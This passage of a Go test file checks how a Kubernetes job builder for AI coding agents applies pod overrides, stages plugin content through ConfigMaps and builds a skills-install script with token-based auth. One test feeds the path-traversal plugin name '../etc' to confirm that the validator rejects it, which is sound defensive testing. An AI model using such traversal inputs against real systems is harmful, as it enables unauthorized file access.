	if terms[0].PodAffinityTerm.TopologyKey != "kubernetes.io/hostname" {
		t.Errorf("Expected topologyKey kubernetes.io/hostname, got %q",
			terms[0].PodAffinityTerm.TopologyKey)
	}
}

func TestBuildJob_PodOverridesImagePullSecrets(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-image-pull-secrets",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Image:  "registry.corp.internal/agents/claude-code:v1",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				ImagePullSecrets: []corev1.LocalObjectReference{
					{Name: "corp-registry-creds"},
					{Name: "secondary-registry-creds"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	got := job.Spec.Template.Spec.ImagePullSecrets
	if len(got) != 2 {
		t.Fatalf("Expected 2 imagePullSecrets, got %d", len(got))
	}
	if got[0].Name != "corp-registry-creds" {
		t.Errorf("imagePullSecrets[0] = %q, want %q", got[0].Name, "corp-registry-creds")
	}
	if got[1].Name != "secondary-registry-creds" {
		t.Errorf("imagePullSecrets[1] = %q, want %q", got[1].Name, "secondary-registry-creds")
	}
}

func TestBuildJob_PodOverridesRuntimeClassName(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-runtime-class",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				RuntimeClassName: ptr.To("gvisor"),
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	got := job.Spec.Template.Spec.RuntimeClassName
	if got == nil || *got != "gvisor" {
		t.Errorf("RuntimeClassName = %v, want %q", got, "gvisor")
	}
}

func TestBuildJob_PodOverridesAllFields(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-all-overrides",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeCodex,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "openai-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				Labels: map[string]string{
					"team": "platform",
				},
				Resources: &corev1.ResourceRequirements{
					Limits: corev1.ResourceList{
						corev1.ResourceMemory: resource.MustParse("4Gi"),
					},
				},
				ActiveDeadlineSeconds: int64Ptr(3600),
				Env: []corev1.EnvVar{
					{Name: "HTTPS_PROXY", Value: "http://proxy:8080"},
				},
				NodeSelector: map[string]string{
					"pool": "agents",
				},
				Tolerations: []corev1.Toleration{
					{
						Key:      "dedicated",
						Operator: corev1.TolerationOpEqual,
						Value:    "ai-agents",
						Effect:   corev1.TaintEffectNoSchedule,
					},
				},
				Affinity: &corev1.Affinity{
					NodeAffinity: &corev1.NodeAffinity{
						PreferredDuringSchedulingIgnoredDuringExecution: []corev1.PreferredSchedulingTerm{
							{
								Weight: 80,
								Preference: corev1.NodeSelectorTerm{
									MatchExpressions: []corev1.NodeSelectorRequirement{
										{
											Key:      "node.kubernetes.io/instance-type",
											Operator: corev1.NodeSelectorOpIn,
											Values:   []string{"m5.2xlarge"},
										},
									},
								},
							},
						},
					},
				},
				ImagePullSecrets: []corev1.LocalObjectReference{
					{Name: "corp-registry-creds"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Labels
	if job.Labels["team"] != "platform" {
		t.Errorf("Expected job label team=platform, got %q", job.Labels["team"])
	}
	if job.Spec.Template.Labels["team"] != "platform" {
		t.Errorf("Expected pod label team=platform, got %q", job.Spec.Template.Labels["team"])
	}

	// Resources
	memLimit := container.Resources.Limits[corev1.ResourceMemory]
	if memLimit.String() != "4Gi" {
		t.Errorf("Expected memory limit 4Gi, got %s", memLimit.String())
	}

	// ActiveDeadlineSeconds
	if job.Spec.ActiveDeadlineSeconds == nil || *job.Spec.ActiveDeadlineSeconds != 3600 {
		t.Errorf("Expected ActiveDeadlineSeconds 3600, got %v", job.Spec.ActiveDeadlineSeconds)
	}

	// Env
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		}
	}
	if envMap["HTTPS_PROXY"] != "http://proxy:8080" {
		t.Errorf("Expected HTTPS_PROXY=http://proxy:8080, got %q", envMap["HTTPS_PROXY"])
	}

	// NodeSelector
	if job.Spec.Template.Spec.NodeSelector["pool"] != "agents" {
		t.Errorf("Expected nodeSelector pool=agents, got %q", job.Spec.Template.Spec.NodeSelector["pool"])
	}

	// Tolerations
	tols := job.Spec.Template.Spec.Tolerations
	if len(tols) != 1 || tols[0].Key != "dedicated" || tols[0].Value != "ai-agents" {
		t.Errorf("Expected tolerations [dedicated=ai-agents], got %+v", tols)
	}

	// Affinity
	if job.Spec.Template.Spec.Affinity == nil || job.Spec.Template.Spec.Affinity.NodeAffinity == nil {
		t.Fatal("Expected NodeAffinity to be set")
	}

	// ImagePullSecrets
	ips := job.Spec.Template.Spec.ImagePullSecrets
	if len(ips) != 1 || ips[0].Name != "corp-registry-creds" {
		t.Errorf("Expected imagePullSecrets [corp-registry-creds], got %+v", ips)
	}
}

func TestBuildJob_PodOverridesLabels(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-labels",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				Labels: map[string]string{
					"team":        "platform",
					"cost-center": "engineering",
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// Custom labels should be present on both the Job and Pod template.
	for _, labels := range []map[string]string{job.Labels, job.Spec.Template.Labels} {
		if labels["team"] != "platform" {
			t.Errorf("Expected label team=platform, got %q", labels["team"])
		}
		if labels["cost-center"] != "engineering" {
			t.Errorf("Expected label cost-center=engineering, got %q", labels["cost-center"])
		}
		// Built-in labels should still be present.
		if labels["kelos.dev/task"] != "test-labels" {
			t.Errorf("Expected built-in label kelos.dev/task=test-labels, got %q", labels["kelos.dev/task"])
		}
	}
}

func TestBuildJob_PodOverridesLabelsBuiltinPrecedence(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-labels-precedence",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				Labels: map[string]string{
					"kelos.dev/component": "should-be-overridden",
					"custom":              "allowed",
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// Built-in label should take precedence over user-specified conflict.
	for _, labels := range []map[string]string{job.Labels, job.Spec.Template.Labels} {
		if labels["kelos.dev/component"] != "task" {
			t.Errorf("Expected built-in kelos.dev/component=task to take precedence, got %q", labels["kelos.dev/component"])
		}
		if labels["custom"] != "allowed" {
			t.Errorf("Expected custom label custom=allowed, got %q", labels["custom"])
		}
	}
}

func TestBuildJob_NoPodOverrides(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-no-overrides",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// No resources should be set.
	if len(container.Resources.Requests) != 0 || len(container.Resources.Limits) != 0 {
		t.Error("Expected no resources to be set when PodOverrides is nil")
	}

	// No ActiveDeadlineSeconds.
	if job.Spec.ActiveDeadlineSeconds != nil {
		t.Error("Expected no ActiveDeadlineSeconds when PodOverrides is nil")
	}

	// No NodeSelector.
	if job.Spec.Template.Spec.NodeSelector != nil {
		t.Error("Expected no NodeSelector when PodOverrides is nil")
	}

	// No Tolerations.
	if job.Spec.Template.Spec.Tolerations != nil {
		t.Error("Expected no Tolerations when PodOverrides is nil")
	}

	// No Affinity.
	if job.Spec.Template.Spec.Affinity != nil {
		t.Error("Expected no Affinity when PodOverrides is nil")
	}

	// No ImagePullSecrets.
	if job.Spec.Template.Spec.ImagePullSecrets != nil {
		t.Error("Expected no ImagePullSecrets when PodOverrides is nil")
	}

	// No RuntimeClassName.
	if job.Spec.Template.Spec.RuntimeClassName != nil {
		t.Error("Expected no RuntimeClassName when PodOverrides is nil")
	}
}

func TestBuildJob_AgentConfigAgentsMD(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-agentsmd",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		AgentsMD: "Follow TDD. Always write tests first.",
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// KELOS_AGENTS_MD should be set.
	foundAgentsMD := false
	for _, env := range container.Env {
		if env.Name == "KELOS_AGENTS_MD" {
			foundAgentsMD = true
			if env.Value != "Follow TDD. Always write tests first." {
				t.Errorf("KELOS_AGENTS_MD value: expected %q, got %q", "Follow TDD. Always write tests first.", env.Value)
			}
		}
	}
	if !foundAgentsMD {
		t.Error("Expected KELOS_AGENTS_MD env var to be set")
	}

	// No plugin volume or init containers should be created.
	if len(job.Spec.Template.Spec.Volumes) != 0 {
		t.Errorf("Expected no volumes, got %d", len(job.Spec.Template.Spec.Volumes))
	}
	if len(job.Spec.Template.Spec.InitContainers) != 0 {
		t.Errorf("Expected no init containers, got %d", len(job.Spec.Template.Spec.InitContainers))
	}
}

func TestBuildJob_AgentConfigPlugins(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-plugins",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		Plugins: []kelos.PluginSpec{
			{
				Name: "team-tools",
				Skills: []kelos.SkillDefinition{
					{Name: "deploy", Content: "Deploy instructions here"},
				},
				Agents: []kelos.AgentDefinition{
					{Name: "reviewer", Content: "You are a code reviewer"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// Should have plugin volume.
	foundPluginVolume := false
	for _, v := range job.Spec.Template.Spec.Volumes {
		if v.Name == PluginVolumeName {
			foundPluginVolume = true
			if v.VolumeSource.EmptyDir == nil {
				t.Error("Expected EmptyDir volume source for plugin volume")
			}
		}
	}
	if !foundPluginVolume {
		t.Error("Expected plugin volume to be created")
	}

	// Should have a staging volume sourcing the per-task plugin ConfigMap,
	// with items projecting each key to its nested plugin path.
	var stagingVolume *corev1.Volume
	for i := range job.Spec.Template.Spec.Volumes {
		if job.Spec.Template.Spec.Volumes[i].Name == PluginStagingVolumeName {
			stagingVolume = &job.Spec.Template.Spec.Volumes[i]
		}
	}
	if stagingVolume == nil {
		t.Fatal("Expected plugin staging volume to be created")
	}
	if stagingVolume.VolumeSource.ConfigMap == nil {
		t.Fatal("Expected ConfigMap volume source for plugin staging volume")
	}
	if got, want := stagingVolume.VolumeSource.ConfigMap.Name, PluginConfigMapName(task.Name); got != want {
		t.Errorf("Expected staging volume ConfigMap name %q, got %q", want, got)
	}
	itemPaths := map[string]string{}
	for _, item := range stagingVolume.VolumeSource.ConfigMap.Items {
		itemPaths[item.Key] = item.Path
	}
	if itemPaths["p0-s0"] != "team-tools/skills/deploy/SKILL.md" {
		t.Errorf("Expected item p0-s0 to map to skill path, got %q", itemPaths["p0-s0"])
	}
	if itemPaths["p0-a0"] != "team-tools/agents/reviewer.md" {
		t.Errorf("Expected item p0-a0 to map to agent path, got %q", itemPaths["p0-a0"])
	}

	// Should have plugin-setup init container.
	if len(job.Spec.Template.Spec.InitContainers) != 1 {
		t.Fatalf("Expected 1 init container, got %d", len(job.Spec.Template.Spec.InitContainers))
	}
	initContainer := job.Spec.Template.Spec.InitContainers[0]
	if initContainer.Name != "plugin-setup" {
		t.Errorf("Expected init container name %q, got %q", "plugin-setup", initContainer.Name)
	}
	if initContainer.Image != GitCloneImage {
		t.Errorf("Expected init container image %q, got %q", GitCloneImage, initContainer.Image)
	}

	// The init script must be the constant copy script: plugin content is
	// staged via the ConfigMap volume, never inlined into the sh -c
	// argument (Linux caps a single execve argument at 128KiB).
	if got := initContainer.Command[2]; got != pluginSetupScript {
		t.Errorf("Expected constant plugin setup script %q, got %q", pluginSetupScript, got)
	}
	if strings.Contains(initContainer.Command[2], "base64") {
		t.Error("Expected plugin setup script to not inline base64 content")
	}

	// Init container should mount the staging volume read-only and the
	// writable plugin volume.
	stagingMounted := false
	pluginMounted := false
	for _, vm := range initContainer.VolumeMounts {
		if vm.Name == PluginStagingVolumeName && vm.MountPath == PluginStagingMountPath && vm.ReadOnly {
			stagingMounted = true
		}
		if vm.Name == PluginVolumeName && vm.MountPath == PluginMountPath {
			pluginMounted = true
		}
	}
	if !stagingMounted {
		t.Error("Expected read-only staging volume mount on plugin-setup init container")
	}
	if !pluginMounted {
		t.Error("Expected plugin volume mount on plugin-setup init container")
	}

	// Main container should have plugin volume mount.
	container := job.Spec.Template.Spec.Containers[0]
	foundPluginMount := false
	for _, vm := range container.VolumeMounts {
		if vm.Name == PluginVolumeName && vm.MountPath == PluginMountPath {
			foundPluginMount = true
		}
	}
	if !foundPluginMount {
		t.Error("Expected plugin volume mount on main container")
	}

	// KELOS_PLUGIN_DIR should be set.
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		}
	}
	if envMap["KELOS_PLUGIN_DIR"] != PluginMountPath {
		t.Errorf("Expected KELOS_PLUGIN_DIR=%q, got %q", PluginMountPath, envMap["KELOS_PLUGIN_DIR"])
	}
}

func TestBuildPluginConfigMap(t *testing.T) {
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-plugins",
			Namespace: "default",
		},
	}

	plugins := []kelos.PluginSpec{
		{
			Name: "team-tools",
			Skills: []kelos.SkillDefinition{
				{Name: "deploy", Content: "Deploy instructions here"},
				{Name: "release", Content: "Release instructions here"},
			},
			Agents: []kelos.AgentDefinition{
				{Name: "reviewer", Content: "You are a code reviewer"},
			},
		},
		{
			Name: "extra",
			Agents: []kelos.AgentDefinition{
				{Name: "linter", Content: "You are a linter"},
			},
		},
	}

	configMap, err := buildPluginConfigMap(task, plugins)
	if err != nil {
		t.Fatalf("buildPluginConfigMap() returned error: %v", err)
	}

	if configMap.Name != "test-plugins-plugins" {
		t.Errorf("Expected ConfigMap name %q, got %q", "test-plugins-plugins", configMap.Name)
	}
	if configMap.Namespace != "default" {
		t.Errorf("Expected ConfigMap namespace %q, got %q", "default", configMap.Namespace)
	}

	wantData := map[string]string{
		"p0-s0": "Deploy instructions here",
		"p0-s1": "Release instructions here",
		"p0-a0": "You are a code reviewer",
		"p1-a0": "You are a linter",
	}
	if len(configMap.Data) != len(wantData) {
		t.Fatalf("Expected %d data keys, got %d: %v", len(wantData), len(configMap.Data), configMap.Data)
	}
	for key, want := range wantData {
		if got := configMap.Data[key]; got != want {
			t.Errorf("Expected data[%q]=%q, got %q", key, want, got)
		}
	}

	// The volume items must map each flat key to its nested plugin path.
	_, items, err := buildPluginConfigMapData(plugins)
	if err != nil {
		t.Fatalf("buildPluginConfigMapData() returned error: %v", err)
	}
	wantPaths := map[string]string{
		"p0-s0": "team-tools/skills/deploy/SKILL.md",
		"p0-s1": "team-tools/skills/release/SKILL.md",
		"p0-a0": "team-tools/agents/reviewer.md",
		"p1-a0": "extra/agents/linter.md",
	}
	if len(items) != len(wantPaths) {
		t.Fatalf("Expected %d volume items, got %d: %v", len(wantPaths), len(items), items)
	}
	for _, item := range items {
		if want := wantPaths[item.Key]; item.Path != want {
			t.Errorf("Expected item %q path %q, got %q", item.Key, want, item.Path)
		}
	}
}

func TestBuildPluginConfigMap_InvalidNames(t *testing.T) {
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{Name: "test-plugins", Namespace: "default"},
	}

	_, err := buildPluginConfigMap(task, []kelos.PluginSpec{
		{Name: "../etc", Skills: []kelos.SkillDefinition{{Name: "s", Content: "c"}}},
	})
	if err == nil {
		t.Fatal("Expected error for plugin name with path separators, got nil")
	}
	if !strings.Contains(err.Error(), "path separators") {
		t.Errorf("Expected error about path separators, got: %v", err)
	}
}

func TestBuildPluginConfigMap_TooLarge(t *testing.T) {
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{Name: "test-plugins", Namespace: "default"},
	}

	plugins := []kelos.PluginSpec{
		{
			Name: "huge",
			Skills: []kelos.SkillDefinition{
				{Name: "big", Content: strings.Repeat("x", kelos.MaxInlinePluginContentBytes+1)},
			},
		},
	}

	_, err := buildPluginConfigMap(task, plugins)
	if err == nil {
		t.Fatal("Expected error for oversized plugin content, got nil")
	}
	if !strings.Contains(err.Error(), "ConfigMap budget") {
		t.Errorf("Expected error about ConfigMap budget, got: %v", err)
	}

	// Build must reject the same payload instead of silently truncating.
	builder := NewJobBuilder()
	buildTask := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{Name: "test-plugins", Namespace: "default"},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}
	_, err = builder.Build(buildTask, nil, &kelos.AgentConfigSpec{Plugins: plugins}, "Fix issue")
	if err == nil {
		t.Fatal("Expected Build() to fail for oversized plugin content, got nil")
	}
	if !strings.Contains(err.Error(), "ConfigMap budget") {
		t.Errorf("Expected Build() error about ConfigMap budget, got: %v", err)
	}
}

func TestBuildJob_AgentConfigFull(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-full-config",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		AgentsMD: "Follow TDD",
		Plugins: []kelos.PluginSpec{
			{
				Name: "tools",
				Skills: []kelos.SkillDefinition{
					{Name: "deploy", Content: "Deploy content"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		}
	}

	// Both env vars should be set.
	if envMap["KELOS_AGENTS_MD"] != "Follow TDD" {
		t.Errorf("Expected KELOS_AGENTS_MD=%q, got %q", "Follow TDD", envMap["KELOS_AGENTS_MD"])
	}
	if envMap["KELOS_PLUGIN_DIR"] != PluginMountPath {
		t.Errorf("Expected KELOS_PLUGIN_DIR=%q, got %q", PluginMountPath, envMap["KELOS_PLUGIN_DIR"])
	}

	// Should have plugin + ConfigMap staging volumes and init container.
	if len(job.Spec.Template.Spec.Volumes) != 2 {
		t.Errorf("Expected 2 volumes (plugin + staging), got %d", len(job.Spec.Template.Spec.Volumes))
	}
	if len(job.Spec.Template.Spec.InitContainers) != 1 {
		t.Errorf("Expected 1 init container, got %d", len(job.Spec.Template.Spec.InitContainers))
	}
}

func TestBuildJob_AgentConfigSkills(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-skills",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		Skills: []kelos.SkillsShSpec{
			{Source: "vercel-labs/agent-skills", Skill: "deploy"},
			{Source: "anthropics/skills"},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// Should have plugin volume.
	foundPluginVolume := false
	for _, v := range job.Spec.Template.Spec.Volumes {
		if v.Name == PluginVolumeName {
			foundPluginVolume = true
			if v.VolumeSource.EmptyDir == nil {
				t.Error("Expected EmptyDir volume source for plugin volume")
			}
		}
	}
	if !foundPluginVolume {
		t.Error("Expected plugin volume to be created")
	}

	// Should have skills-install init container.
	if len(job.Spec.Template.Spec.InitContainers) != 1 {
		t.Fatalf("Expected 1 init container, got %d", len(job.Spec.Template.Spec.InitContainers))
	}
	initContainer := job.Spec.Template.Spec.InitContainers[0]
	if initContainer.Name != "skills-install" {
		t.Errorf("Expected init container name %q, got %q", "skills-install", initContainer.Name)
	}
	if initContainer.Image != NodeImage {
		t.Errorf("Expected init container image %q, got %q", NodeImage, initContainer.Image)
	}

	// Verify HOME env var is set to plugin mount path.
	homeSet := false
	for _, env := range initContainer.Env {
		if env.Name == "HOME" && env.Value == PluginMountPath {
			homeSet = true
		}
	}
	if !homeSet {
		t.Error("Expected HOME env var set to plugin mount path")
	}

	script := initContainer.Command[2]
	if !strings.Contains(script, "npx -y skills add 'vercel-labs/agent-skills' -a universal -y -g -s 'deploy'") {
		t.Errorf("Expected script to contain skills add with skill flag, got: %s", script)
	}
	if !strings.Contains(script, "npx -y skills add 'anthropics/skills' -a universal -y -g") {
		t.Errorf("Expected script to contain skills add without skill flag, got: %s", script)
	}
	installDir := PluginMountPath + "/.agents/skills"
	pluginSkillsDir := PluginMountPath + "/" + SkillsShPluginName + "/skills"
	if !strings.Contains(script, fmt.Sprintf("for skill_path in '%s'/* '%s'/.[!.]* '%s'/..?*; do", installDir, installDir, installDir)) ||
		!strings.Contains(script, fmt.Sprintf("mv \"$skill_path\" '%s'/", pluginSkillsDir)) {
		t.Errorf("Expected script to move installed skills into the plugin layout, got: %s", script)
	}
	if !strings.Contains(script, "[ \"$moved_skills\" -gt 0 ] ||") {
		t.Errorf("Expected script to fail when no skills were installed, got: %s", script)
	}

	// Main container should have plugin volume mount and KELOS_PLUGIN_DIR.
	container := job.Spec.Template.Spec.Containers[0]
	foundPluginMount := false
	for _, vm := range container.VolumeMounts {
		if vm.Name == PluginVolumeName && vm.MountPath == PluginMountPath {
			foundPluginMount = true
		}
	}
	if !foundPluginMount {
		t.Error("Expected plugin volume mount on main container")
	}

	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		}
	}
	if envMap["KELOS_PLUGIN_DIR"] != PluginMountPath {
		t.Errorf("Expected KELOS_PLUGIN_DIR=%q, got %q", PluginMountPath, envMap["KELOS_PLUGIN_DIR"])
	}
}

func TestBuildJob_AgentConfigSkillsWithSecretRef(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-skills-auth",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		Skills: []kelos.SkillsShSpec{
			{Source: "org/private-skills", Skill: "deploy", SecretRef: &kelos.SecretReference{Name: "skills-token"}},
			{Source: "org/private-tools", SecretRef: &kelos.SecretReference{Name: "skills-token"}},
			{Source: "https://ghe.example.com:8443/team/private-skills.git", SecretRef: &kelos.SecretReference{Name: "ghe-skills-token"}},
			{Source: "public/skills"},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	if len(job.Spec.Template.Spec.InitContainers) != 1 {
		t.Fatalf("Expected 1 init container, got %d", len(job.Spec.Template.Spec.InitContainers))
	}
	initContainer := job.Spec.Template.Spec.InitContainers[0]
	if initContainer.Name != "skills-install" {
		t.Fatalf("Expected init container name %q, got %q", "skills-install", initContainer.Name)
	}

	envByName := map[string]corev1.EnvVar{}
	for _, env := range initContainer.Env {
		envByName[env.Name] = env
	}
	if envByName["HOME"].Value != PluginMountPath {
		t.Errorf("HOME = %q, want %q", envByName["HOME"].Value, PluginMountPath)
	}
	for envName, secretName := range map[string]string{
		"KELOS_SKILLS_GITHUB_TOKEN_0": "skills-token",
		"KELOS_SKILLS_GITHUB_TOKEN_1": "ghe-skills-token",
	} {
		env, ok := envByName[envName]
		if !ok {
			t.Fatalf("Missing env %s", envName)
		}
		if env.ValueFrom == nil || env.ValueFrom.SecretKeyRef == nil {
			t.Fatalf("%s should come from secretKeyRef, got %#v", envName, env.ValueFrom)
		}
		if env.ValueFrom.SecretKeyRef.Name != secretName {
			t.Errorf("%s secret name = %q, want %q", envName, env.ValueFrom.SecretKeyRef.Name, secretName)
		}
		if env.ValueFrom.SecretKeyRef.Key != GitHubTokenSecretKey {
			t.Errorf("%s secret key = %q, want %q", envName, env.ValueFrom.SecretKeyRef.Key, GitHubTokenSecretKey)
		}
	}
	if _, ok := envByName["KELOS_SKILLS_GITHUB_TOKEN_2"]; ok {
		t.Error("Expected duplicate skills-token references to share one env var")
	}

	script := initContainer.Command[2]
	for _, want := range []string{
		"cat > /tmp/kelos-skills-askpass",
		"GIT_ASKPASS=/tmp/kelos-skills-askpass",
		"GIT_TERMINAL_PROMPT=0",
		`GITHUB_TOKEN="${KELOS_SKILLS_GITHUB_TOKEN_0}"`,
		`GH_TOKEN="${KELOS_SKILLS_GITHUB_TOKEN_0}"`,
		`GITHUB_TOKEN="${KELOS_SKILLS_GITHUB_TOKEN_1}"`,
		"GH_HOST='ghe.example.com:8443'",
		`GH_ENTERPRISE_TOKEN="${KELOS_SKILLS_GITHUB_TOKEN_1}"`,
		"npx -y skills add 'public/skills' -a universal -y -g",
	} {
		if !strings.Contains(script, want) {
			t.Errorf("Expected script to contain %q, got: %s", want, script)
		}
	}
	if strings.Contains(script, "skills-token") || strings.Contains(script, "ghe-skills-token") {
		t.Errorf("Script should not contain Secret names, got: %s", script)
	}
}

func TestBuildJob_AgentConfigSkillsWithPlugins(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-skills-plugins",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	agentConfig := &kelos.AgentConfigSpec{
		Plugins: []kelos.PluginSpec{
			{
				Name: "team-tools",
				Skills: []kelos.SkillDefinition{
					{Name: "review", Content: "Review the PR"},
				},
			},
		},
		Skills: []kelos.SkillsShSpec{
			{Source: "vercel-labs/agent-skills", Skill: "deploy"},
		},
	}

	job, err := builder.Build(task, nil, agentConfig, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// Should have exactly 1 plugin volume.
	pluginVolumeCount := 0
	for _, v := range job.Spec.Template.Spec.Volumes {
		if v.Name == PluginVolumeName {
			pluginVolumeCount++
		}
	}
	if pluginVolumeCount != 1 {
		t.Errorf("Expected exactly 1 plugin volume, got %d", pluginVolumeCount)
	}

	// Should have both plugin-setup and skills-install init containers.
	if len(job.Spec.Template.Spec.InitContainers) != 2 {
